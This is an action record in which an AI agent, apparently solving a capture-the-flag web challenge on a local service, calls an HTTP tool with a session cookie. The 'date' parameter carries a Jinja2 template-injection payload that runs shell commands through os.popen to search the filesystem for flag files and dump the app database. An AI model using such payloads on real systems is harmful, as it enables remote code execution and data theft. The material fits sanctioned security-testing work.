# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, expect 200 with find results; if 302 re-login once","directly_call_identifier":"ssti_find_flag_files","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=.eJwlzrkNwzAMAMBdVKcgZfGxlzEoPnBaO66C7J4AuQnu3fY68zra9jrvfLT9GW1rHB3QVhcOUJtAUoUk6BG6MjL1ZTCMLuCT2As7FmqQZRANAZurkgYvXS2h1F1GWI3RTVTFpcB6OlcSIoA6YubUBV210qn9IveV53-D7fMFgckvCg.atYhjQ.PmTRLKF4NtShW47-RCTVAJ3i9gE","https":"auto","method":"GET","query-params":"date={{ cycler.__init__.__globals__.os.popen('find / -name \"*flag*\" -not -path \"/proc/*\" -not -path \"/sys/*\" 2\u003e/dev/null; echo ====; strings /app/instance/database.db').read() }}","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:5003/remind"},"next_movements":[{"content":"find 全盘 *flag* 文件并全量 strings database.db，确认 flag 是否在其它位置或数据库中","id":"ssti_flag_app_logic_db","op":"doing"}]}
```

